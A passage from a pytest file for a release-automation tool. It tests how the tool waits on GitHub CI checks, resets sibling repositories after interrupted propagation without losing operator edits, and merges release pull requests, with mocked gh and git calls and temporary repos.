    for ten minutes. The waiter keeps waiting instead of blaming the skipped
    required ``check`` on the cancel, then judges the gate by the re-run:
    a later success passes, a failure fails.
    """
    now = {"t": _WAITER_EPOCH}

    def script(t: float) -> list[dict[str, object]]:
        return _gate_beside_rerun(None if t - _WAITER_EPOCH < 600 else rerun)

    if fails:
        with pytest.raises(ReleaseError, match=r"check.*skipped.*test"):
            _drive_waiter(
                monkeypatch, now, script, protection=_protection_requiring("check")
            )
    else:
        _drive_waiter(
            monkeypatch, now, script, protection=_protection_requiring("check")
        )
    assert now["t"] - _WAITER_EPOCH >= 600


def test_wait_for_required_checks_bounds_the_wait_for_a_cancelled_check_rerun(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A re-run that never finishes fails at the pending-check limit.

    The deferred verdict is not an unbounded wait: the re-run of ``test``
    counts as a pending check, so it fails after 45 minutes and is named.
    """
    now = {"t": _WAITER_EPOCH}

    def script(_t: float) -> list[dict[str, object]]:
        return _gate_beside_rerun(None)

    with pytest.raises(ReleaseError, match=r"within 45 minutes.*: test\b"):
        _drive_waiter(
            monkeypatch, now, script, protection=_protection_requiring("check")
        )
    assert now["t"] - _WAITER_EPOCH >= timeouts.REQUIRED_CHECK_APPEAR


def test_wait_for_required_checks_passes_a_required_check_skipped_by_design(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A required check skipped with no failure elsewhere still passes.

    Repositories skip jobs on purpose (a path filter, an ``if:`` on the
    event); with every other check green the skip is not a failure signal.
    """
    _run_waiter_once(monkeypatch, _skipped_gate_nodes("SUCCESS"))


def test_wait_for_required_checks_ungoverned_failure_fails_before_the_skip_rule(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """On an ungoverned repo every check is waited on, so a failure fails first.

    The skipped-gate rule never decides an ungoverned wait: the failed check
    is itself one of the checks the release waits on.
    """

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        if _is_protection_call(cmd):
            return _protection_response(protected=False)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        body = _graphql_checks_response(_skipped_gate_nodes("FAILURE"))
        return _as_mock(CompletedProcessSpec(stdout=json.dumps(body)))

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    with pytest.raises(ReleaseError, match=r"^CI checks failed on PR #42: test$"):
        _wait_for_required_checks("gh", "/tmp", 42)


def _graphql_null_page_info_response(page_info: object = None) -> dict[str, object]:
    """A rollup whose ``contexts.pageInfo`` is ``page_info``, by default null.

    GitHub sends neither null, nor a list, nor a ``hasNextPage`` that is not
    a boolean.
    """
    response = _graphql_checks_response([_check_node("lint", required=True, done=True)])
    data = cast("dict[str, object]", response["data"])
    repository = cast("dict[str, object]", data["repository"])
    pull_request = cast("dict[str, object]", repository["pullRequest"])
    commits = cast("dict[str, object]", pull_request["commits"])
    nodes = cast("list[dict[str, object]]", commits["nodes"])
    commit = cast("dict[str, object]", nodes[0]["commit"])
    rollup = cast("dict[str, object]", commit["statusCheckRollup"])
    contexts = cast("dict[str, object]", rollup["contexts"])
    contexts["pageInfo"] = page_info
    return response


@pytest.mark.parametrize(
    "page_info",
    [
        pytest.param(None, id="null"),
        pytest.param([], id="empty-list"),
        pytest.param({}, id="no-has-next-page"),
        pytest.param({"hasNextPage": "false"}, id="string-has-next-page"),
        pytest.param({"hasNextPage": None}, id="null-has-next-page"),
    ],
)
def test_wait_for_required_checks_null_page_info_strikes_out(
    monkeypatch: pytest.MonkeyPatch, page_info: object
) -> None:
    """A malformed ``pageInfo`` on every poll ends the wait after five strikes.

    ``pageInfo`` must be an object whose ``hasNextPage`` is a boolean; null,
    a list, or a missing or non-boolean ``hasNextPage`` is no evidence about
    a second page, so the poll counts as a malformed response.

    The response parses as far as the rollup, so it must not reset the
    structural-failure count before ``pageInfo`` is checked; otherwise the
    count never passes one and the wait runs to the two-hour deadline.
    """
    polls = 0

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        nonlocal polls
        if _is_protection_call(cmd):
            return _protection_response(protected=True)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        polls += 1
        body = _graphql_null_page_info_response(page_info)
        return _as_mock(CompletedProcessSpec(stdout=json.dumps(body)))

    def _noop_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    monkeypatch.setattr("time.sleep", _noop_sleep)
    monkeypatch.setattr("time.time", _make_fake_clock(step=1.0))
    with pytest.raises(
        ReleaseError, match="Unexpected GraphQL response structure 5 consecutive"
    ):
        _wait_for_required_checks("gh", "/tmp", 42)
    assert polls == 5


@pytest.mark.parametrize(
    "base_ref",
    [
        pytest.param(None, id="null"),
        pytest.param("", id="empty"),
        pytest.param(7, id="number"),
    ],
)
def test_wait_for_required_checks_malformed_base_ref_strikes_out(
    monkeypatch: pytest.MonkeyPatch, base_ref: object
) -> None:
    """A ``baseRefName`` that is not a non-empty string is a malformed response.

    The base branch names the governance the release reads; a null, empty or
    non-string name would read the governance of a branch that does not
    exist (``None``, or a path with an empty segment). Each such poll counts
    as a structural strike, so the wait ends after five, and no governance
    is read.
    """
    polls = 0
    governance_reads = 0

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        nonlocal polls, governance_reads
        if _is_protection_call(cmd) or _is_ruleset_call(cmd):
            governance_reads += 1
            return _protection_response(protected=True)
        polls += 1
        node = _check_node("check", required=True, done=True)
        body = _graphql_checks_response([node])
        repository = cast("dict[str, object]", body["data"])["repository"]
        pull_request = cast("dict[str, object]", repository)["pullRequest"]
        cast("dict[str, object]", pull_request)["baseRefName"] = base_ref
        return _as_mock(CompletedProcessSpec(stdout=json.dumps(body)))

    def _noop_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    monkeypatch.setattr("time.sleep", _noop_sleep)
    monkeypatch.setattr("time.time", _make_fake_clock(step=1.0))
    with pytest.raises(
        ReleaseError, match="Unexpected GraphQL response structure 5 consecutive"
    ):
        _wait_for_required_checks("gh", "/tmp", 42)
    assert polls == 5
    assert governance_reads == 0


def test_wait_for_required_checks_fails_when_contexts_span_two_pages(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """More than 100 check contexts fails loudly instead of reading page one.

    The query reads the first 100 contexts; a required check on the second
    page would be invisible, so a passing first page proves nothing.
    """
    nodes = [_check_node("check", required=True, done=True)]
    with pytest.raises(
        ReleaseError, match=r"More than 100 CI checks.*PR #42.*only the first 100"
    ):
        _run_waiter_once(monkeypatch, nodes, has_next_page=True)


def test_wait_for_required_checks_stops_promptly_when_interrupted(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A polling worker must observe the interrupt within one iteration.

    SIGINT reaches only the main thread, so the worker must consult the shared
    flag to stop polling and let the executor finish joining.
    """

    check_nodes: list[dict[str, object]] = [
        {
            "name": "lint",
            "isRequired": True,
            "conclusion": "SUCCESS",
            "status": "COMPLETED",
        },
    ]

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        if _is_protection_call(cmd):
            return _protection_response(protected=True)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_checks_response(check_nodes))
        result.stderr = ""
        return result

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    release.interrupt_event().set()
    try:
        with pytest.raises(ReleaseError, match="Interrupted while waiting"):
            _wait_for_required_checks("gh", "/tmp", 42)
    finally:
        release.interrupt_event().clear()


# --- _reset_propagation_siblings ---


def test_reset_propagation_siblings_resets_propagation_branch(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Resets siblings on propagate/v* branches to main."""

    root = _make_release_project(tmp_path)
    info = detect(root)

    checkout_calls: list[list[str]] = []

    def fake_run(cmd: list[str], **kwargs: object) -> MagicMock:
        result = MagicMock()
        result.returncode = 0
        if cmd[1:3] == ["branch", "--show-current"]:
            result.stdout = "propagate/v1.0.0-punt-kit-claude-plugins\n"
        elif len(cmd) > 1 and cmd[1] == "checkout":
            checkout_calls.append(list(cmd))
            result.stdout = ""
        else:
            result.stdout = ""
        result.stderr = ""
        return result

    def fake_resolve(r: object, name: str) -> object:
        return tmp_path / name

    monkeypatch.setattr(release, "_resolve_sibling", fake_resolve)
    monkeypatch.setattr(release, "_run", fake_run)
    _reset_propagation_siblings(info)
    assert any("main" in c for c in checkout_calls)


def test_reset_propagation_siblings_skips_feature_branches(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Does not touch siblings on non-propagation branches."""

    root = _make_release_project(tmp_path)
    info = detect(root)

    checkout_calls: list[list[str]] = []

    def fake_run(cmd: list[str], **kwargs: object) -> MagicMock:
        result = MagicMock()
        result.returncode = 0
        if cmd[1:3] == ["branch", "--show-current"]:
            result.stdout = "fix/some-other-work\n"
        elif len(cmd) > 1 and cmd[1] == "checkout":
            checkout_calls.append(list(cmd))
        result.stderr = ""
        return result

    def fake_resolve(r: object, name: str) -> object:
        return tmp_path / name

    monkeypatch.setattr(release, "_resolve_sibling", fake_resolve)
    monkeypatch.setattr(release, "_run", fake_run)
    _reset_propagation_siblings(info)
    assert not checkout_calls  # Should not have attempted any checkout


def test_reset_propagation_siblings_continues_on_error_when_fail_on_error_false(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """With fail_on_error=False, a checkout failure does not abort remaining ones."""

    root = _make_release_project(tmp_path)
    info = detect(root)

    siblings_seen: list[str] = []
    call_num = 0

    def fake_run(cmd: list[str], **kwargs: object) -> MagicMock:
        nonlocal call_num
        call_num += 1
        result = MagicMock()
        result.returncode = 0
        result.stderr = ""
        if cmd[1:3] == ["branch", "--show-current"]:
            result.stdout = "propagate/v1.0.0\n"
        elif len(cmd) > 1 and cmd[1] == "checkout":
            # Fail checkout for first sibling, succeed for rest
            cwd = str(kwargs.get("cwd", ""))
            siblings_seen.append(cwd)
            if len(siblings_seen) == 1:
                result.returncode = 1
                result.stderr = "checkout failed"
            else:
                result.stdout = ""
        else:
            result.stdout = ""
        return result

    sibling_names = ["punt-kit", "claude-plugins", ".github", "public-website"]

    def fake_resolve(r: object, name: str) -> object:
        return tmp_path / name if name in sibling_names else None

    monkeypatch.setattr(release, "_resolve_sibling", fake_resolve)
    monkeypatch.setattr(release, "_run", fake_run)

    # Should not raise even though first checkout fails
    _reset_propagation_siblings(info, fail_on_error=False)
    # At least 2 checkout attempts: one failed, one succeeded
    assert len(siblings_seen) >= 2


def test_reset_propagation_siblings_fails_on_error_when_fail_on_error_true(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """With fail_on_error=True (default), a checkout failure raises ReleaseError."""

    root = _make_release_project(tmp_path)
    info = detect(root)

    def fake_run(cmd: list[str], **kwargs: object) -> MagicMock:
        result = MagicMock()
        result.returncode = 0
        result.stderr = ""
        if cmd[1:3] == ["branch", "--show-current"]:
            result.stdout = "propagate/v1.0.0\n"
        elif len(cmd) > 1 and cmd[1] == "checkout":
            result.returncode = 1
            result.stderr = "checkout failed"
            result.stdout = ""
        else:
            result.stdout = ""
        return result

    def fake_resolve(r: object, name: str) -> object:
        return tmp_path / name

    monkeypatch.setattr(release, "_resolve_sibling", fake_resolve)
    monkeypatch.setattr(release, "_run", fake_run)

    with pytest.raises(
        ReleaseError, match=r"Could not return sibling claude-plugins to main"
    ):
        _reset_propagation_siblings(info, fail_on_error=True)


def _make_dirty_sibling(parent: Path, name: str, tracked_files: dict[str, str]) -> Path:
    """Create a sibling repo committed with ``tracked_files`` at HEAD.

    Returns the sibling path. Caller mutates any tracked file after the
    initial commit to produce the dirty-on-main state phase 10's mid-write
    interruption leaves behind.
    """
    sib = parent / name
    sib.mkdir(parents=True)
    d = str(sib)
    _git(["init", "-b", "main"], cwd=d)
    _git(["config", "user.email", "test@test.com"], cwd=d)
    _git(["config", "user.name", "Test"], cwd=d)
    for rel, content in tracked_files.items():
        target = sib / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "seed"], cwd=d)
    return sib


def test_reset_propagation_siblings_restores_dirty_owned_file(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Restore a propagation-owned edit on main so a resume can retry the write.

    The fixture models a timeout after writing projects.json but before creating
    the propagation branch.
    """

    root = _make_release_project(tmp_path)
    info = detect(root)

    original = '[{"id": "punt-kit", "version": "0.1.0"}]\n'
    sib = _make_dirty_sibling(
        tmp_path, "public-website", {"src/data/projects.json": original}
    )
    # Simulate the mid-phase-10 interruption: the propagation write landed
    # before _sibling_pr_merge's checkout hung.
    (sib / "src" / "data" / "projects.json").write_text(
        '[{"id": "punt-kit", "version": "0.2.0"}]\n'
    )

    def fake_resolve(_root: object, name: str) -> Path | None:
        return sib if name == "public-website" else None

    monkeypatch.setattr(release, "_resolve_sibling", fake_resolve)

    _reset_propagation_siblings(info)

    restored = (sib / "src" / "data" / "projects.json").read_text()
    assert restored == original, "propagation-owned file should be restored to HEAD"

    status = subprocess.run(
        ["git", "status", "--porcelain"],
        cwd=str(sib),
        capture_output=True,
        text=True,
        check=True,
    )
    assert status.stdout.strip() == "", "sibling should be clean after reset"


def test_reset_propagation_siblings_leaves_unrelated_dirty_untouched(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Modifications outside _PROPAGATION_OWNED_PATHS survive the reset.

    The guarantee is scoped to paths, not to intent: a change to a file
    the release owns IS discarded, including one an operator made by
    hand, because the reset cannot tell the two apart. What it can
    promise is that nothing outside the owned set is touched — a sibling
    with only unrelated modifications is left entirely alone for the
    existing SiblingRepo.validate guard to trip on, as it does today.
    """

    root = _make_release_project(tmp_path)
    info = detect(root)

    original_unrelated = "operator was here\n"
    sib = _make_dirty_sibling(
        tmp_path,
        "public-website",
        {
            "src/data/projects.json": '[{"id": "punt-kit", "version": "0.1.0"}]\n',
            "docs/notes.md": original_unrelated,
        },
    )
    # Operator work — not owned by punt release run.
    (sib / "docs" / "notes.md").write_text("operator edited this\n")

    def fake_resolve(_root: object, name: str) -> Path | None:
        return sib if name == "public-website" else None

    monkeypatch.setattr(release, "_resolve_sibling", fake_resolve)

    _reset_propagation_siblings(info)

    assert (sib / "docs" / "notes.md").read_text() == "operator edited this\n"
    status = subprocess.run(
        ["git", "status", "--porcelain"],
        cwd=str(sib),
        capture_output=True,
        text=True,
        check=True,
    )
    # Modification survives — the guard is expected to trip on it next.
    assert "docs/notes.md" in status.stdout


def test_reset_propagation_siblings_mixed_dirt_preserves_unrelated(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """When both owned and unrelated files are dirty, unrelated survives.

    This is the sharp edge: an interrupted propagation left the owned
    file dirty AND the operator has a modification of their own in the
    same sibling. The reset must not destroy the operator's file, even
    at the cost of leaving the owned file dirty for the guard to trip
    on — losing operator work is unrecoverable, letting the guard fail
    once is not.
    """

    root = _make_release_project(tmp_path)
    info = detect(root)

    owned_original = '[{"id": "punt-kit", "version": "0.1.0"}]\n'
    unrelated_original = "operator was here\n"
    sib = _make_dirty_sibling(
        tmp_path,
        "public-website",
        {
            "src/data/projects.json": owned_original,
            "docs/notes.md": unrelated_original,
        },
    )
    (sib / "src" / "data" / "projects.json").write_text(
        '[{"id": "punt-kit", "version": "0.2.0"}]\n'
    )
    (sib / "docs" / "notes.md").write_text("operator edited this\n")

    def fake_resolve(_root: object, name: str) -> Path | None:
        return sib if name == "public-website" else None

    monkeypatch.setattr(release, "_resolve_sibling", fake_resolve)

    _reset_propagation_siblings(info)

    # The one that MUST survive.
    assert (sib / "docs" / "notes.md").read_text() == "operator edited this\n"


# --- PrMerger.merge: stale same-named PRs ---

_LOCAL_HEAD = "a" * 40
_STALE_HEAD = "b" * 40
_MERGE_OID = "c" * 40


def _fake_gh_run(
    pr_list: list[dict[str, object]],
    *,
    merge_rc: int = 0,
    merge_stderr: str = "",
    view_states: list[str] | None = None,
) -> tuple[object, list[list[str]]]:
    """Build a fake ``_run`` covering the git/gh commands _pr_merge issues.

    ``view_states`` is consumed one state per ``gh pr view`` call; the last
    entry repeats once exhausted.
    """
    issued: list[list[str]] = []
    states = list(view_states or ["OPEN"])

    def fake_run(cmd: list[str], **kwargs: object) -> MagicMock:
        issued.append(list(cmd))
        r = MagicMock()
        r.returncode = 0
        r.stdout = ""
        r.stderr = ""
        if cmd[:2] == ["git", "rev-parse"]:
            r.stdout = "abc1234\n" if "--short" in cmd else _LOCAL_HEAD + "\n"
        elif cmd[:3] == ["gh", "pr", "list"]:
            r.stdout = json.dumps(pr_list)
        elif cmd[:3] == ["gh", "pr", "create"]:
            r.stdout = "https://github.com/punt-labs/proj/pull/99\n"
        elif cmd[:3] == ["gh", "pr", "view"] and "mergeCommit" in cmd:
            # `--jq .mergeCommit.oid` — raw oid, no JSON envelope.
            r.stdout = f"{_MERGE_OID}\n"
        elif cmd[:3] == ["gh", "pr", "view"]:
            state = states.pop(0) if len(states) > 1 else states[0]
            r.stdout = json.dumps({"state": state})
        elif cmd[:3] == ["gh", "pr", "merge"]:
            r.returncode = merge_rc
            r.stderr = merge_stderr
        return r

    return fake_run, issued


def _patch_pr_merge_env(
    monkeypatch: pytest.MonkeyPatch,
    fake_run: object,
    waited_prs: list[int],
) -> None:
    """Wire _pr_merge to the fake gh environment."""

    def fake_which(_name: str) -> str:
        return "gh"

    def fake_wait(_gh: str, _cwd: str, pr: int) -> None:
        waited_prs.append(pr)

    def fake_resolve_threads(_gh: str, _cwd: str, _pr: int) -> None:
        return None

    monkeypatch.setattr(shutil, "which", fake_which)
    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_wait_for_required_checks", fake_wait)
    monkeypatch.setattr(release, "_resolve_pr_threads", fake_resolve_threads)


def test_pr_merge_ignores_closed_pr_creates_fresh(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A CLOSED same-named PR is not resumed; a fresh PR is created.

    Resuming a closed PR waits forever on CI that will never run again.
    """
    fake_run, issued = _fake_gh_run(
        [{"number": 7, "state": "CLOSED", "headRefOid": _LOCAL_HEAD}],
        view_states=["MERGED"],
    )
    waited: list[int] = []
    _patch_pr_merge_env(monkeypatch, fake_run, waited)

    _pr_merge(cwd=tmp_path, branch="release/v0.2.0", title="chore: release v0.2.0")

    created = [c for c in issued if c[:3] == ["gh", "pr", "create"]]
    assert created, "expected a fresh PR instead of reusing the closed one"
    assert waited == [99]


def test_pr_merge_stale_merged_pr_not_treated_as_current(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A MERGED PR at a different head does not short-circuit the release.

    Treating it as current skips the version bump and tags an unbumped
    commit (build/tag version mismatch).
    """
    fake_run, issued = _fake_gh_run(
        [{"number": 5, "state": "MERGED", "headRefOid": _STALE_HEAD}],
        view_states=["MERGED"],
    )
    waited: list[int] = []
    _patch_pr_merge_env(monkeypatch, fake_run, waited)

    _pr_merge(cwd=tmp_path, branch="release/v0.2.0", title="chore: release v0.2.0")

    created = [c for c in issued if c[:3] == ["gh", "pr", "create"]]
    assert created, "expected a fresh PR instead of reusing the stale merged one"
    assert waited == [99]


def test_pr_merge_matching_merged_pr_short_circuits(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A MERGED PR at the local branch head is the completed release."""
    fake_run, issued = _fake_gh_run(
        [{"number": 5, "state": "MERGED", "headRefOid": _LOCAL_HEAD}],
    )
    waited: list[int] = []
    _patch_pr_merge_env(monkeypatch, fake_run, waited)

    sha = _pr_merge(
        cwd=tmp_path, branch="release/v0.2.0", title="chore: release v0.2.0"
    )

    assert sha == _MERGE_OID
    created = [c for c in issued if c[:3] == ["gh", "pr", "create"]]
    assert not created
    assert waited == []


def test_pr_merge_resumes_open_pr_over_a_merged_one(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """An OPEN PR is the current release even beside a MERGED one at the same head."""
    fake_run, issued = _fake_gh_run(
        [
            {"number": 5, "state": "MERGED", "headRefOid": _LOCAL_HEAD},
            {"number": 7, "state": "OPEN", "headRefOid": _LOCAL_HEAD},
        ],
        view_states=["OPEN", "MERGED"],
    )
    waited: list[int] = []
    _patch_pr_merge_env(monkeypatch, fake_run, waited)

    _pr_merge(cwd=tmp_path, branch="release/v0.2.0", title="chore: release v0.2.0")

    assert waited == [7]
    assert not [c for c in issued if c[:3] == ["gh", "pr", "create"]]


def test_pr_merge_sync_local_main_diagnoses_checkout_failure(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A failing `git checkout main` while fast-forwarding local main after
    an already-merged PR must diagnose, not leak a raw CalledProcessError.

    `PrMerger.merge` delegates this synchronization to `LocalMainSync`,
    which must not use an unqualified check=True default."""
    base_fake_run, _issued = _fake_gh_run(
        [{"number": 5, "state": "MERGED", "headRefOid": _LOCAL_HEAD}],
    )
    base_run = cast("Callable[..., object]", base_fake_run)

    def fake_run(cmd: list[str], **kwargs: object) -> object:
        if cmd == ["git", "checkout", "main"]:
            r = MagicMock()
            r.returncode = 1
            r.stdout = ""
            r.stderr = "error: pre-checkout hook rejected"
            return r
        return base_run(cmd, **kwargs)

    waited: list[int] = []
    _patch_pr_merge_env(monkeypatch, fake_run, waited)

    with pytest.raises(ReleaseError, match="git checkout main failed"):
        _pr_merge(cwd=tmp_path, branch="release/v0.2.0", title="chore: release v0.2.0")


def test_pr_merge_sync_local_main_diagnoses_fetch_failure(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A failing fetch while synchronizing local main must diagnose."""
    base_fake_run, _issued = _fake_gh_run(
        [{"number": 5, "state": "MERGED", "headRefOid": _LOCAL_HEAD}],
    )
    base_run = cast("Callable[..., object]", base_fake_run)

    def fake_run(cmd: list[str], **kwargs: object) -> object:
        if cmd == ["git", "fetch", "origin", "main"]:
            r = MagicMock()
            r.returncode = 1
            r.stdout = ""
            r.stderr = "fatal: unable to access origin"
            return r
        return base_run(cmd, **kwargs)

    waited: list[int] = []
    _patch_pr_merge_env(monkeypatch, fake_run, waited)

    with pytest.raises(ReleaseError, match="git fetch origin main failed"):
        _pr_merge(cwd=tmp_path, branch="release/v0.2.0", title="chore: release v0.2.0")


@pytest.mark.parametrize(
    "scenario",
    [
        "fast-forward",
        "squash",
        "reverted",
        "foreign",
        "dirty",
        "hidden-untracked",
        "backup-failure",
    ],
)
def test_pr_merge_sync_local_main_real_git(
    tmp_path: Path,
    scenario: str,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """Only clean, release-owned divergence can be replaced by the squash."""
    root = tmp_path / "checkout"
    root.mkdir()
    _init_git_repo_with_bare_remote(root, tmp_path / "remote.git")
    cwd = str(root)
    base = _git_out(["rev-parse", "HEAD"], cwd=cwd)
    _git(["checkout", "-b", "release/v1.0.0"], cwd=cwd)
    (root / "release.txt").write_text("release\n")
    _git(["add", "release.txt"], cwd=cwd)
    _git(["commit", "-m", "prepare release"], cwd=cwd)
    prepared = _git_out(["rev-parse", "HEAD"], cwd=cwd)
    if scenario == "reverted":
        _git(["revert", "--no-edit", "HEAD"], cwd=cwd)
    head = _git_out(["rev-parse", "HEAD"], cwd=cwd)
    _git(["push", "origin", "release/v1.0.0"], cwd=cwd)

    _git(["checkout", "-b", "merged", base], cwd=cwd)
    _git(["merge", "--squash", "release/v1.0.0"], cwd=cwd)
    _git(["commit", "--allow-empty", "-m", "squashed release"], cwd=cwd)
    merged = _git_out(["rev-parse", "HEAD"], cwd=cwd)
    assert merged != head
    _git(["push", "origin", "HEAD:main"], cwd=cwd)

    _git(["checkout", "main"], cwd=cwd)
    if scenario != "fast-forward":
        _git(
            ["merge", "--ff-only", prepared if scenario == "reverted" else head],
            cwd=cwd,
        )
    if scenario == "foreign":
        _git(["commit", "--allow-empty", "-m", "unrelated work"], cwd=cwd)
    before = _git_out(["rev-parse", "HEAD"], cwd=cwd)
    if scenario == "dirty":
        (root / "release.txt").write_text("uncommitted work\n")
    if scenario == "hidden-untracked":
        _git(["config", "status.showUntrackedFiles", "no"], cwd=cwd)
        (root / "untracked.txt").write_text("uncommitted work\n")
    issued: list[list[str]] = []
    monkeypatch.setattr("shutil.which", _fake_which_gh)
    ops = _fault_ops(
        real_run=_recording_run(issued, ["git"]),
        rules=[
            FaultRule(
                match=["gh", "pr", "list"],
                response=CompletedProcessSpec(
                    stdout=json.dumps(
                        [{"number": 1, "state": "MERGED", "headRefOid": head}]
                    )
                ),
            ),
            FaultRule(
                match=["gh", "pr", "view"],
                response=CompletedProcessSpec(stdout=merged),
            ),
        ],
    )
    if scenario == "backup-failure":
        ops.append_rule(
            FaultRule(
                match=["git", "update-ref", "refs/punt-release/main-before-sync"],
                response=CompletedProcessSpec(returncode=1, stderr="cannot lock ref"),
            )
        )
    merger = PrMerger(ops=ops)

    def sync() -> str:
        return merger.merge(
            cwd=root,
            branch="release/v1.0.0",
            title="release",
            wait_for_checks=lambda _gh, _cwd, _number: None,
            resolve_threads=lambda _gh, _cwd, _number: None,
        )

    ref = "refs/punt-release/main-before-sync"
    if scenario in {"foreign", "dirty", "hidden-untracked", "backup-failure"}:
        error = (
            "update-ref .* failed"
            if scenario == "backup-failure"
            else "Local main diverges"
        )
        with pytest.raises(ReleaseError, match=error) as caught:
            sync()
        message = str(caught.value)
        assert before in message
        assert "--resume-from tag" in message
        if scenario != "backup-failure":
            assert (
                "outside the pushed release head"
                if scenario == "foreign"
                else "dirty working tree"
            ) in message
        assert _git_out(["rev-parse", "HEAD"], cwd=cwd) == before
        assert ["git", "reset", "--hard", "origin/main"] not in issued
        assert (
            subprocess.run(
                ["git", "show-ref", "--verify", ref], cwd=cwd, capture_output=True
            ).returncode
            != 0
        )
        if scenario == "dirty":
            assert (root / "release.txt").read_text() == "uncommitted work\n"
        if scenario == "hidden-untracked":
            assert (root / "untracked.txt").read_text() == "uncommitted work\n"
    else:
        assert sync() == merged
        assert _git_out(["rev-parse", "HEAD"], cwd=cwd) == merged
        assert (["git", "reset", "--hard", "origin/main"] in issued) == (
            scenario in {"squash", "reverted"}
        )
        if scenario in {"squash", "reverted"}:
            assert _git_out(["rev-parse", ref], cwd=cwd) == before
            assert _git_out(["show", f"{ref}:release.txt"], cwd=cwd) == "release"
            output = capsys.readouterr().out
            assert ref in output
            assert before in output
            assert "git cherry-pick" in output
            assert f"git reset --hard {ref}" in output
            assert issued.index(["git", "update-ref", ref, before]) < issued.index(
                ["git", "reset", "--hard", "origin/main"]
            )
        if scenario == "reverted":
            assert not (root / "release.txt").exists()


def test_pr_merge_branch_deletion_404_is_success(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A failed post-merge branch deletion does not fail a merged PR.

    Repos with "automatically delete head branches" remove the branch
    during the merge; gh's own DELETE then gets a 404 and exits non-zero
    even though the merge succeeded.
    """
    fake_run, issued = _fake_gh_run(
        [{"number": 42, "state": "OPEN", "headRefOid": _LOCAL_HEAD}],
        merge_rc=1,
        merge_stderr=(
            "failed to delete remote branch release/v0.2.0: "
            "HTTP 404: Reference does not exist"
        ),
        view_states=["OPEN", "MERGED"],
    )
    waited: list[int] = []
    _patch_pr_merge_env(monkeypatch, fake_run, waited)

    sha = _pr_merge(
        cwd=tmp_path, branch="release/v0.2.0", title="chore: release v0.2.0"
    )

    assert sha == _MERGE_OID
    merges = [c for c in issued if c[:3] == ["gh", "pr", "merge"]]
    assert len(merges) == 1, "merge must not be retried once the PR is MERGED"


def test_pr_merge_real_merge_failure_still_fails(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A merge failure on a PR that is genuinely not merged still fails."""
    fake_run, _issued = _fake_gh_run(
        [{"number": 42, "state": "OPEN", "headRefOid": _LOCAL_HEAD}],
        merge_rc=1,
        merge_stderr="GraphQL: Merge conflict detected",
        view_states=["OPEN"],
    )
    waited: list[int] = []
    _patch_pr_merge_env(monkeypatch, fake_run, waited)

    with pytest.raises(
        ReleaseError, match=r"Failed to merge PR #42: GraphQL: Merge conflict detected"
    ):
        _pr_merge(cwd=tmp_path, branch="release/v0.2.0", title="chore: release v0.2.0")


# --- PrMerger.merge: squash-merge retry loop past attempt 1 ---
#
# The loop's ``time.sleep(wait)`` call lives in pr_merge.py, which shares
# the process's one ``time`` module object with release.py (only one
# ``import time`` per module, no ``from time import sleep`` anywhere in
# either) — so patching ``punt_kit.phases.shared.pr_merge.time.sleep``
# reaches the same attribute every other module's ``time.sleep(...)`` call
# reads, with no real wall-clock spent on any of these tests.


def _fake_which_gh(_name: str) -> str:
    """Patched in for ``shutil.which`` so ``PrMerger.merge``'s own
    ``shutil.which("gh")`` lookup resolves without a real ``gh`` binary on
    ``PATH`` — matches ``tests/test_gh_fixture_contracts.py``'s convention.
    """
    return "gh"


# --- Phase 7: github release ---


def test_phase7_github_release_create_failure_diagnoses(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A `gh release create` failure (network/permission) must diagnose loudly.

    Phase 7 needs an isolated failure-path test of its own.
    """

    root = _make_release_project(tmp_path)
    (root / "CHANGELOG.md").write_text("## [0.2.0] - 2026-03-01\n\n- New feature\n")
    info = detect(root)
    monkeypatch.setattr(shutil, "which", _fake_which_gh)

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["gh", "release", "view", "v0.2.0"],
                response=CompletedProcessSpec(returncode=1),
            ),
            FaultRule(
